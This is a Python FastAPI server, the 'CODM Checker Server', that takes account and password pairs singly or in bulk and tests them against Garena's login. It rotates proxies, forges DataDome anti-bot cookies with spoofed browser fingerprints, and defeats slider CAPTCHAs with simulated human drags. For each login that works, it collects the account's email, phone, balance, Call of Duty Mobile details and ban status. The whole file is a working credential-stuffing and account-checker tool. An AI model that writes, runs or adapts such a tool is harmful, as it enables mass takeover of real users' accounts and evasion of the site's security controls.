#!/usr/bin/env python3
# pip install fastapi "uvicorn[standard]" cloakbrowser==0.6.5 pydantic playwright aiohttp
# uvicorn codm_server:app --host 0.0.0.0 --port 8000 --workers 1

from __future__ import annotations

import asyncio
import json
import logging
import math
import os
import random
import re
import time
import uuid
import urllib.parse
from contextlib import asynccontextmanager
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel

HOST          = os.getenv("HOST", "0.0.0.0")
PORT          = int(os.getenv("PORT", "8000"))
POOL_SIZE     = int(os.getenv("POOL_SIZE", "1"))
HEADLESS      = os.getenv("HEADLESS", "0") == "1"
CHECK_TIMEOUT = int(os.getenv("CHECK_TIMEOUT", "90"))
CLOAK_LICENSE = os.getenv("CLOAKBROWSER_LICENSE_KEY") or None
COOKIE_FILE   = os.getenv("COOKIE_FILE", "fresh_cookie.txt")
PROXIES_FILE  = os.getenv("PROXIES_FILE", "proxies.txt")
os.environ.setdefault("CLOAKBROWSER_SUPPRESS_FONT_WARNING", "1")

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
log = logging.getLogger("codm-server")

# ── Browser backend ─────────────────────────────────────────────────────
_BACKEND = None
_launch_async = None

try:
    from cloakbrowser import launch_async as _cloak_launch_async
    _launch_async = _cloak_launch_async
    _BACKEND = "cloak"
    log.info("backend: cloakbrowser launch_async")
except Exception as e_cloak:
    log.warning("cloakbrowser unavailable (%s); trying playwright", e_cloak)
    try:
        from playwright.async_api import async_playwright as _async_playwright

        async def _pw_launch_async(headless: bool = True, **kwargs: Any) -> Any:
            pw = await _async_playwright().start()
            browser = await pw.chromium.launch(
                headless=headless,
                args=[
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-blink-features=AutomationControlled",
                    "--disable-gpu",
                ],
            )
            browser._pw = pw
            return browser

        _launch_async = _pw_launch_async
        _BACKEND = "playwright"
        log.info("backend: playwright async chromium")
    except Exception as e_pw:
        raise SystemExit(f"no browser backend: cloak={e_cloak} pw={e_pw}") from e_pw


class BrowserPool:
    def __init__(self, size: int):
        self.size = max(1, size)
        self._queue: asyncio.Queue = asyncio.Queue()
        self._all: List[Any] = []

    async def start(self) -> None:
        log.info("launching %s browser(s) via %s headless=%s", self.size, _BACKEND, HEADLESS)
        for i in range(self.size):
            b = await self._launch_one(i)
            self._all.append(b)
            await self._queue.put(b)
            log.info("  [%s/%s] ready", i + 1, self.size)

    async def _launch_one(self, idx: int) -> Any:
        kwargs: Dict[str, Any] = {"headless": HEADLESS}
        if _BACKEND == "cloak":
            kwargs["args"] = [
                "--no-sandbox", "--disable-dev-shm-usage",
                "--disable-blink-features=AutomationControlled", "--disable-gpu",
            ]
            if CLOAK_LICENSE:
                kwargs["license_key"] = CLOAK_LICENSE
            try:
                return await _launch_async(**kwargs, humanize=True)
            except TypeError:
                return await _launch_async(**kwargs)
        return await _launch_async(headless=HEADLESS)

    async def acquire(self) -> Any:
        return await self._queue.get()

    async def release(self, browser: Any) -> None:
        await self._queue.put(browser)

    async def stop(self) -> None:
        for browser in self._all:
            try:
                close = getattr(browser, "close", None)
                if close:
                    r = close()
                    if asyncio.iscoroutine(r):
                        await r
                pw = getattr(browser, "_pw", None)
                if pw is not None:
                    stop = getattr(pw, "stop", None)
                    if stop:
                        r = stop()
                        if asyncio.iscoroutine(r):
                            await r
            except Exception:
                pass
        self._all.clear()


async def _maybe_await(x: Any) -> Any:
    if asyncio.iscoroutine(x):
        return await x
    return x


# ── Proxy Manager ───────────────────────────────────────────────────────
PROXIES: List[str] = []

def load_proxies() -> None:
    global PROXIES
    if not os.path.exists(PROXIES_FILE):
        log.warning(f"{PROXIES_FILE} not found. Proceeding without proxies.")
        return
    try:
        with open(PROXIES_FILE, "r", encoding="utf-8") as f:
            lines = f.read().splitlines()
        for line in lines:
            p = line.strip()
            if not p:
                continue
            if not p.startswith("http"):
                p = "http://" + p
            PROXIES.append(p)
        log.info(f"Loaded {len(PROXIES)} proxies from {PROXIES_FILE}")
    except Exception as e:
        log.error(f"Error loading proxies: {e}")

def get_random_proxy() -> Optional[str]:
    if not PROXIES:
        return None
    return random.choice(PROXIES)

def format_proxy_for_playwright(proxy_url: Optional[str]) -> Optional[Dict[str, str]]:
    if not proxy_url:
        return None
    parsed = urllib.parse.urlparse(proxy_url)
    if not parsed.hostname or not parsed.port:
        return None
    res = {"server": f"http://{parsed.hostname}:{parsed.port}"}
    if parsed.username and parsed.password:
        res["username"] = parsed.username
        res["password"] = parsed.password
    return res


# ── DataDome Cookie Fetchers ────────────────────────────────────────────
async def fetch_datadome_cookie(proxy_url: Optional[str] = None, retries: int = 3) -> Optional[str]:
    """
    Dynamically fetches a fresh DataDome cookie via the provided proxy.
    """
    url = "https://dd.garena.com/js/"
    headers = {
        "accept": "*/*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://sso.garena.com",
        "referer": "https://sso.garena.com/",
        "sec-ch-ua": '"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    }

    js_data = {
        "ttst": 76.7, "ifov": False, "hc": 4, "br_oh": 824, "br_ow": 1536,
        "ua": headers["user-agent"], "wbd": False, "dp0": True,
        "tagpu": 5.738, "wdif": False, "npmtm": False, "br_h": 738,
        "br_w": 260, "isf": False, "nddc": 1, "rs_h": 864, "rs_w": 1536,
        "lg": "en-US", "pr": 1.25, "tz": -480, "ext": 0, "dvm": 1,
        "dvc": 1, "jsf": 1, "jsv": "4.35.4"
    }
    payload = {
        "jsData": json.dumps(js_data, separators=(",", ":")),
        "eventCounters": "[]",
        "jsType": "ch",
        "cid": "KOWn3t9QNk3dJJJEkpZJpspfb2HPZIVs0KSR7RYTscx5iO7o84cw95j40zFFG7mpfbKxmfhAOs~bM8Lr8cHia2JZ3Cq2LAn5k6XAKkONfSSad99Wu36EhKYyODGCZwae",
        "ddk": "AE3F04AD3F0D3A462481A337485081",
        "Referer": "https://sso.garena.com/",
        "request": "/",
        "responsePage": "origin",
        "ddv": "4.35.4",
    }
    data = "&".join(f"{k}={urllib.parse.quote(str(v))}" for k, v in payload.items())

    for attempt in range(retries):
        try:
            async with aiohttp.ClientSession(headers=headers) as session:
                async with session.post(url, data=data, proxy=proxy_url, timeout=15) as resp:
                    if resp.status != 200:
                        log.debug(f"datadome fetch status: {resp.status}")
                        continue
                    body = await resp.json()
                    cookie_string = body.get("cookie", "")
                    if "datadome=" not in cookie_string:
                        continue
                    for part in cookie_string.split(";"):
                        if part.strip().startswith("datadome="):
                            return part.strip().split("=", 1)[1]
        except Exception as e:
            log.debug(f"datadome fetch error: {e}")
            await asyncio.sleep(1.0 * (attempt + 1))
    return None


def load_datadome_cookie_file() -> Optional[str]:
    """
    Reads the DataDome cookie from fresh_cookie.txt as a fallback.
    """
    if not os.path.exists(COOKIE_FILE):
        return None

    try:
        with open(COOKIE_FILE, "r", encoding="utf-8") as f:
            raw = f.read().strip()
        if not raw:
            return None
        if ";" in raw:
            for part in raw.split(";"):
                part = part.strip()
                if part.startswith("datadome="):
                    return part.split("=", 1)[1]
        if raw.startswith("datadome="):
            return raw.split("=", 1)[1]
        return raw
    except Exception as e:
        log.error(f"Error reading {COOKIE_FILE}: {e}")
        return None


async def _fetch_json(page: Any, url: str) -> Optional[Any]:
    js = (
        "(async () => { try {"
        f"  const r = await fetch({json.dumps(url)}, {{credentials: 'include'}});"
        "  if (!r.ok) return {__status: r.status};"
        "  return await r.json();"
        "} catch (e) { return {__error: String(e)}; } })()"
    )
    try:
        result = page.evaluate(js)
        if asyncio.iscoroutine(result):
            result = await result
        return result
    except Exception:
        return None


async def _fill_first(page: Any, selectors: List[str], value: str) -> bool:
    for sel in selectors:
        try:
            r = page.fill(sel, value, timeout=4000)
            if asyncio.iscoroutine(r):
                await r
            return True
        except Exception:
            continue
    return False


async def _click_first(page: Any, selectors: List[str]) -> bool:
    for sel in selectors:
        try:
            r = page.click(sel, timeout=4000)
            if asyncio.iscoroutine(r):
                await r
            return True
        except Exception:
            continue
    return False


def _mask_email(email: str) -> str:
    if not email or "@" not in email:
        return email
    local, _, domain = email.partition("@")
    if len(local) <= 2:
        return f"{local[0]}***@{domain}"
    return f"{local[0]}{'*' * (len(local) - 2)}{local[-1]}@{domain}"


def _mask_phone(phone: str) -> str:
    digits = re.sub(r"\D", "", phone)
    if len(digits) < 6:
        return phone
    return f"+{digits[:-6]}{'*' * 4}{digits[-2:]}"


# ── Slider Solver Fallback ──────────────────────────────────────────────
_SLIDER_FIND_JS = r"""() => {
  const sels = [
    '#aliyunCaptcha-sliding-slider',
    '#aliyunCaptcha-sliding-wrapper .slider',
    '.nc_iconfont.btn_slide', '.btn_slide', '.slidetounlock',
    '[class*="slider-btn"]', '[class*="slide-btn"]',
    '[class*="captcha"] [class*="slider"]',
    '[class*="slide"] [class*="handler"]',
    '[class*="slide"] [class*="button"]',
    'div[role="slider"]', '.geetest_slider_button', '.geetest_btn',
  ];
  for (const sel of sels) {
    const el = document.querySelector(sel);
    if (!el) continue;
    const r = el.getBoundingClientRect();
    if (r.width > 8 && r.height > 8) {
      const wrap = el.closest('#aliyunCaptcha-sliding-wrapper')
        || el.closest('[class*="slider"]')
        || el.closest('[class*="captcha"]')
        || el.parentElement;
      const pr = wrap ? wrap.getBoundingClientRect() : r;
      return {x:r.x,y:r.y,w:r.width,h:r.height,mt:Math.max(40,pr.width-r.width),sel};
    }
  }
  const walk = document.createTreeWalker(document.body, NodeFilter.SHOW_ELEMENT);
  let n;
  while ((n = walk.nextNode())) {
    const t = (n.textContent || '').trim();
    if (/slide\s+(right|to)/i.test(t) && t.length < 80) {
      const box = n.getBoundingClientRect();
      const handle = n.querySelector('button,[class*="btn"],[class*="slider"],[class*="handler"]') || n;
      const r = handle.getBoundingClientRect();
      if (r.width > 5) {
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:Math.max(40,box.width-r.width,260),sel:'text:slide'};
      }
    }
  }
  return null;
}"""

async def _dispatch_touch(cdp: Any, etype: str, x: float, y: float, keep: bool = False) -> None:
    pts: List[Dict[str, Any]] = [] if keep else [{
        "x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1,
    }]
    try:
        await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception:
        pass


async def _human_drag(ctx: Any, page: Any, sx: float, sy: float, dist: float) -> bool:
    R = lambda a, b: a + random.random() * (b - a)
    pts: List[Dict[str, float]] = []
    x = 0.0
    acc_end = dist * R(0.28, 0.40)
    for i in range(2 + int(random.random() * 2)):
        x += R(3, 7) * (1 + i * 0.6)
        if x > acc_end:
            x = acc_end
            break
        pts.append({"x": x, "d": R(6, 12)})
    nf = 4 + int(random.random() * 3)
    rem = dist - x
    for i in range(nf):
        step = rem / max(1, (nf - i)) * R(0.8, 1.2)
        if step < 4 or x + step >= dist - 1:
            break
        x += step
        pts.append({"x": x, "d": R(2, 5)})
    pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
    pts.append({"x": dist + R(-1, 1), "d": R(5, 9)})
    pts.append({"x": dist, "d": R(3, 6)})

    try:
        cdp = await ctx.new_cdp_session(page)
        await _dispatch_touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _dispatch_touch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch_touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception:
        pass

    try:
        await _maybe_await(page.mouse.move(sx, sy))
        await _maybe_await(page.mouse.down())
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _maybe_await(page.mouse.move(sx + p["x"], sy + dy + R(-0.4, 0.4)))
            await asyncio.sleep(p["d"] / 1000)
        await _maybe_await(page.mouse.up())
        return True
    except Exception as e:
        log.warning("drag failed: %s", e)
        return False


async def _slider_still_visible(page: Any) -> bool:
    try:
        return (await page.evaluate(_SLIDER_FIND_JS)) is not None
    except Exception:
        return False


async def _solve_slider(page: Any, ctx: Any, attempt: int = 0) -> Tuple[bool, str]:
    try:
        box = await page.evaluate(_SLIDER_FIND_JS)
    except Exception as e:
        return False, f"eval_err:{e}"
    if not box:
        return True, "no_slider"

    for _ in range(15):
        try:
            box = await page.evaluate(_SLIDER_FIND_JS)
        except Exception:
            box = None
        if box and box.get("w", 0) > 10:
            break
        await asyncio.sleep(0.12)
    if not box:
        return False, "slider_not_ready"

    dist = min(320.0, max(40.0, float(box.get("mt") or 280)))
    sx = float(box["x"]) + float(box["w"]) / 2
    sy = float(box["y"]) + float(box["h"]) / 2
    log.info("slider drag #%s dist=%.0f sel=%s", attempt, dist, box.get("sel"))

    verify_ok = {"value": False}

    async def on_response(response: Any) -> None:
        url = getattr(response, "url", "") or ""
        if not any(k in url for k in ("verify", "slideVerify", "captcha", "_____tmd_____", "check")):
            return
        try:
            text = await response.text()
            if any(s in text for s in ('"VerifyResult":true', '"success":true', '"Success":true', '"code":0')):
                verify_ok["value"] = True
        except Exception:
            pass

    try:
        page.on("response", on_response)
    except Exception:
        pass

    if not await _human_drag(ctx, page, sx, sy, dist):
        try:
            page.remove_listener("response", on_response)
        except Exception:
            pass
        return False, "drag_failed"

    for _ in range(40):
        if verify_ok["value"]:
            try:
                page.remove_listener("response", on_response)
            except Exception:
                pass
            return True, "verify_confirmed"
        if not await _slider_still_visible(page):
            await asyncio.sleep(0.25)
            if not await _slider_still_visible(page):
                try:
                    page.remove_listener("response", on_response)
                except Exception:
                    pass
                return True, "hidden"
        await asyncio.sleep(0.1)

    try:
        page.remove_listener("response", on_response)
    except Exception:
        pass
    return False, "slider_still_visible"


async def _solve_slider_retries(page: Any, ctx: Any, max_tries: int = 3) -> Tuple[bool, str]:
    last = "no_try"
    for i in range(1, max_tries + 1):
        ok, reason = await _solve_slider(page, ctx, attempt=i)
        last = reason
        if ok:
            return True, reason
        await asyncio.sleep(0.35)
    return False, last


# ── Check core ──────────────────────────────────────────────────────────
async def do_check(browser: Any, account: str, password: str) -> Dict[str, Any]:
    result: Dict[str, Any] = {
        "ok": False, "account": account, "password": password,
        "uid": None, "username": None, "country": None,
        "email_display": None, "formatted_mobile": None,
        "shell_balance": 0, "has_codm": False, "is_clean": False,
        "codm_uid": None, "codm_nickname": None, "codm_level": 0,
        "codm_region": None, "error": None, "elapsed_ms": 0, "slider": None,
    }
    t0 = time.time()
    page = None
    ctx = None
    
    # 1. Assign Proxy
    proxy_url = get_random_proxy()
    pw_proxy = format_proxy_for_playwright(proxy_url)
    
    if proxy_url:
        log.info(f"Using proxy: {proxy_url.split('@')[-1]}") # Log without creds if present
    else:
        log.info("No proxies loaded, running direct.")

    try:
        # 2. Fetch DataDome Cookie
        dd_cookie = await fetch_datadome_cookie(proxy_url)
        if dd_cookie:
            log.info("Dynamically fetched DataDome cookie successfully.")
        else:
            log.warning("Dynamic fetch failed. Checking fresh_cookie.txt fallback.")
            dd_cookie = load_datadome_cookie_file()
            if dd_cookie:
                log.info("Loaded DataDome cookie from file.")
            else:
                log.warning("No DataDome cookie available. Slider may appear.")

        # 3. Build context and inject cookie + proxy
        new_page = getattr(browser, "new_page", None)
        
        # Playwright context kwargs
        ctx_kwargs = {"has_touch": True}
        if pw_proxy:
            ctx_kwargs["proxy"] = pw_proxy

        if new_page is None:
            ctx = await _maybe_await(browser.new_context(**ctx_kwargs))
            if dd_cookie:
                try:
                    await _maybe_await(ctx.add_cookies([{
                        "name": "datadome", "value": dd_cookie, "domain": ".garena.com", "path": "/"
                    }]))
                except Exception as e:
                    log.warning(f"add_cookies failed: {e}")
            page = await _maybe_await(ctx.new_page())
        else:
            try:
                # If it's a context masquerading as a browser (cloakbrowser sometimes does this)
                page = await _maybe_await(browser.new_page())
                ctx = browser
                if dd_cookie and hasattr(page, "context"):
                    try:
                        await _maybe_await(page.context.add_cookies([{
                            "name": "datadome", "value": dd_cookie, "domain": ".garena.com", "path": "/"
                        }]))
                    except Exception as e:
                        log.warning(f"page.context.add_cookies failed: {e}")
            except Exception:
                ctx = await _maybe_await(browser.new_context(**ctx_kwargs))
                if dd_cookie:
                    try:
                        await _maybe_await(ctx.add_cookies([{
                            "name": "datadome", "value": dd_cookie, "domain": ".garena.com", "path": "/"
                        }]))
                    except Exception as e:
                        log.warning(f"add_cookies failed: {e}")
                page = await _maybe_await(ctx.new_page())

        await _maybe_await(page.set_default_timeout(30000))
        await _maybe_await(page.set_default_navigation_timeout(45000))

        await _maybe_await(page.goto(
            "https://sso.garena.com/universal/login"
            "?app_id=10100&redirect_uri=https%3A%2F%2Faccount.garena.com%2F&locale=en",
            wait_until="domcontentloaded",
        ))
        await asyncio.sleep(1.0)

        ok_s, reason_s = await _solve_slider_retries(page, ctx, 2)
        result["slider"] = reason_s

        if not await _fill_first(page, [
            'input[name="account"]', "#account", 'input[type="text"]',
        ], account):
            result["error"] = "account field not found"
            return result

        await asyncio.sleep(0.3)
        if not await _click_first(page, [
            'button[type="submit"]', "button:has-text('Next')",
            'button:has-text("Continue")', ".btn-login",
        ]):
            await _maybe_await(page.press('input[name="account"], #account', "Enter"))

        await asyncio.sleep(0.5)
        ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
        result["slider"] = reason_s

        try:
            await _maybe_await(page.wait_for_selector('input[type="password"]', timeout=12000))
        except Exception:
            ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
            result["slider"] = reason_s
            try:
                await _maybe_await(page.wait_for_selector('input[type="password"]', timeout=8000))
            except Exception:
                err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
                text = (await _maybe_await(err.inner_text())).strip() if err else ""
                result["error"] = f"account rejected: {text[:120] or reason_s or 'unknown'}"
                return result

        await asyncio.sleep(0.3)
        await _fill_first(page, [
            'input[type="password"][name="password"]',
            'input[name="password"]', 'input[type="password"]',
        ], password)
        await asyncio.sleep(0.2)
        if not await _click_first(page, [
            'button[type="submit"]', "button:has-text('Log In')", "button:has-text('Login')",
        ]):
            await _maybe_await(page.press('input[type="password"]', "Enter"))

        await asyncio.sleep(0.7)
        ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
        result["slider"] = reason_s

        try:
            await _maybe_await(page.wait_for_url(
                lambda u: "account.garena.com" in u and "sso.garena.com" not in u,
                timeout=30000,
            ))
        except Exception:
            ok_s, reason_s = await _solve_slider_retries(page, ctx, 2)
            result["slider"] = reason_s
            try:
                await _maybe_await(page.wait_for_url(
                    lambda u: "account.garena.com" in u and "sso.garena.com" not in u,
                    timeout=18000,
                ))
            except Exception:
                two_fa = await _maybe_await(page.query_selector(
                    'input[name="otp"], input[name="code"], [class*="two-factor"], [class*="2fa"]'
                ))
                if two_fa:
                    result["error"] = "2FA required"
                    return result
                if await _slider_still_visible(page):
                    result["error"] = f"slider blocked: {reason_s}"
                    return result
                err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
                if err:
                    text = (await _maybe_await(err.inner_text())).strip()
                    result["error"] = f"login failed: {text[:120]}"
                    return result
                result["error"] = "login timeout"
                return result

        await asyncio.sleep(1.2)

        acc = await _fetch_json(page, "https://account.garena.com/api/account/get")
        if not isinstance(acc, dict) or "__error" in acc or "__status" in acc:
            result["error"] = "account api blocked"
            return result
        if "uid" not in acc and isinstance(acc.get("data"), dict):
            acc = acc["data"]

        result["uid"] = str(acc.get("uid") or acc.get("user_id") or acc.get("id") or "") or None
        result["username"] = acc.get("username") or acc.get("nickname") or acc.get("name")
        result["country"] = acc.get("country") or acc.get("country_code")
        email = acc.get("email") or ""
        mobile = acc.get("mobile") or acc.get("phone") or ""
        result["email_display"] = _mask_email(email) if email else None
        result["formatted_mobile"] = _mask_phone(mobile) if mobile else None
        try:
            result["shell_balance"] = int(
                acc.get("shell") or acc.get("shell_balance") or acc.get("garena_shell") or 0
            )
        except Exception:
            result["shell_balance"] = 0

        games = await _fetch_json(page, "https://account.garena.com/api/account/get_game_bind_list")
        game_list: List[Any] = []
        if isinstance(games, dict):
            game_list = (
                games.get("game_list") or games.get("games")
                or games.get("data") or games.get("list") or []
            )
        elif isinstance(games, list):
            game_list = games

        has_codm = False
        for g in game_list:
            if not isinstance(g, dict):
                continue
            name = str(g.get("game_name") or g.get("name") or "").upper()
            app_id = str(g.get("app_id") or g.get("appid") or g.get("id") or "")
            if "CODM" in name or "CALL OF DUTY" in name or app_id == "10100":
                has_codm = True
                result["codm_uid"] = str(
                    g.get("uid") or g.get("role_uid") or g.get("game_uid") or ""
                ) or None
                result["codm_nickname"] = g.get("nickname") or g.get("role_name") or g.get("ign")
                try:
                    result["codm_level"] = int(g.get("level") or g.get("role_level") or 0)
                except Exception:
                    result["codm_level"] = 0
                result["codm_region"] = g.get("region") or g.get("server") or result["country"]
                break
        result["has_codm"] = has_codm

        security = await _fetch_json(page, "https://account.garena.com/api/account/get_security_status")
        if isinstance(security, dict) and "__error" not in security:
            banned = bool(security.get("is_banned") or security.get("banned"))
            has_email = bool(security.get("email_bound") or security.get("has_email"))
            has_mobile = bool(security.get("mobile_bound") or security.get("has_mobile"))
            has_2fa = bool(security.get("has_2fa") or security.get("twofa_enabled"))
            result["is_clean"] = (not banned) and (has_email or has_mobile or has_2fa)
        else:
            result["is_clean"] = has_codm and bool(result["email_display"] or result["formatted_mobile"])

        result["ok"] = True
        return result
    except Exception as exc:
        result["error"] = f"{type(exc).__name__}: {str(exc)[:120]}"
        return result
    finally:
        result["elapsed_ms"] = int((time.time() - t0) * 1000)
        if page is not None:
            try:
                r = page.close()
                if asyncio.iscoroutine(r):
                    await r
            except Exception:
                pass


# ── Job queue ───────────────────────────────────────────────────────────
pool: Optional[BrowserPool] = None
sem: Optional[asyncio.Semaphore] = None
started_at = time.time()

_jobs: Dict[str, Dict[str, Any]] = {}
_job_lock = asyncio.Lock()
_work_q: asyncio.Queue = asyncio.Queue()


async def _worker_loop() -> None:
    while True:
        job_id = await _work_q.get()
        try:
            async with _job_lock:
                job = _jobs.get(job_id)
                if not job:
                    continue
                job["status"] = "running"
                job["started_at"] = time.time()
                account = job["account"]
                password = job["password"]

            if not pool or not sem:
                result = {
                    "ok": False, "account": account, "password": password,
                    "error": "server not ready",
                }
            else:
                async with sem:
                    browser = await pool.acquire()
                    try:
                        result = await asyncio.wait_for(
                            do_check(browser, account, password),
                            timeout=CHECK_TIMEOUT,
                        )
                    except asyncio.TimeoutError:
                        result = {
                            "ok": False, "account": account, "password": password,
                            "error": "check timeout", "elapsed_ms": CHECK_TIMEOUT * 1000,
                        }
                    except Exception as e:
                        result = {
                            "ok": False, "account": account, "password": password,
                            "error": f"{type(e).__name__}: {e}",
                        }
                    finally:
                        await pool.release(browser)

            async with _job_lock:
                job = _jobs.get(job_id)
                if job:
                    job["status"] = "done"
                    job["result"] = result
                    job["finished_at"] = time.time()
        except Exception as e:
            log.exception("worker error job=%s: %s", job_id, e)
            async with _job_lock:
                job = _jobs.get(job_id)
                if job:
                    job["status"] = "done"
                    job["result"] = {
                        "ok": False, "account": job.get("account"),
                        "password": job.get("password"),
                        "error": f"worker: {type(e).__name__}: {e}",
                    }
        finally:
            _work_q.task_done()


async def _janitor() -> None:
    while True:
        await asyncio.sleep(60)
        now = time.time()
        async with _job_lock:
            dead = [k for k, v in _jobs.items() if now - v.get("created_at", now) > 600]
            for k in dead:
                _jobs.pop(k, None)


@asynccontextmanager
async def lifespan(app: FastAPI):
    global pool, sem
    load_proxies()
    pool = BrowserPool(POOL_SIZE)
    await pool.start()
    sem = asyncio.Semaphore(POOL_SIZE)
    for _ in range(max(1, POOL_SIZE)):
        asyncio.create_task(_worker_loop())
    asyncio.create_task(_janitor())
    log.info("ready. backend=%s pool=%s headless=%s (async jobs)", _BACKEND, POOL_SIZE, HEADLESS)
    yield
    if pool:
        await pool.stop()


app = FastAPI(title="CODM Checker Server", version="1.5.0", lifespan=lifespan)


class CheckRequest(BaseModel):
    account: str
    password: str
    wait: bool = False


@app.get("/health")
async def health() -> Dict[str, Any]:
    async with _job_lock:
        queued = sum(1 for j in _jobs.values() if j["status"] == "queued")
        running = sum(1 for j in _jobs.values() if j["status"] == "running")
    return {
        "ok": True,
        "uptime_s": int(time.time() - started_at),
        "backend": _BACKEND,
        "pool_size": POOL_SIZE,
        "headless": HEADLESS,
        "queue": pool._queue.qsize() if pool else 0,
        "jobs_queued": queued,
        "jobs_running": running,
        "proxies_loaded": len(PROXIES),
    }


@app.post("/check")
async def check(req: CheckRequest) -> JSONResponse:
    if not req.account or not req.password:
        raise HTTPException(400, "account and password required")

    if req.wait:
        if not pool or not sem:
            raise HTTPException(503, "server not ready")
        async with sem:
            browser = await pool.acquire()
            try:
                result = await asyncio.wait_for(
                    do_check(browser, req.account, req.password),
                    timeout=CHECK_TIMEOUT,
                )
            except asyncio.TimeoutError:
                result = {
                    "ok": False, "account": req.account, "password": req.password,
                    "error": "check timeout", "elapsed_ms": CHECK_TIMEOUT * 1000,
                }
            finally:
                await pool.release(browser)
        return JSONResponse(result)

    job_id = uuid.uuid4().hex[:12]
    async with _job_lock:
        _jobs[job_id] = {
            "id": job_id,
            "status": "queued",
            "account": req.account,
            "password": req.password,
            "created_at": time.time(),
            "result": None,
        }
    await _work_q.put(job_id)
    return JSONResponse({
        "job_id": job_id,
        "status": "queued",
        "poll": f"/job/{job_id}",
    })


@app.get("/job/{job_id}")
async def job_status(job_id: str) -> JSONResponse:
    async with _job_lock:
        job = _jobs.get(job_id)
        if not job:
            raise HTTPException(404, "job not found")
        status = job["status"]
        if status == "done":
            result = job.get("result") or {"ok": False, "error": "empty result"}
            return JSONResponse({"job_id": job_id, "status": "done", "result": result})
        return JSONResponse({
            "job_id": job_id,
            "status": status,
            "age_s": int(time.time() - job["created_at"]),
        })


@app.post("/bulk")
async def bulk(reqs: List[CheckRequest]) -> JSONResponse:
    ids = []
    for req in reqs:
        job_id = uuid.uuid4().hex[:12]
        async with _job_lock:
            _jobs[job_id] = {
                "id": job_id,
                "status": "queued",
                "account": req.account,
                "password": req.password,
                "created_at": time.time(),
                "result": None,
            }
        await _work_q.put(job_id)
        ids.append(job_id)
    return JSONResponse({"job_ids": ids})


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("codm_server:app", host=HOST, port=PORT, workers=1)
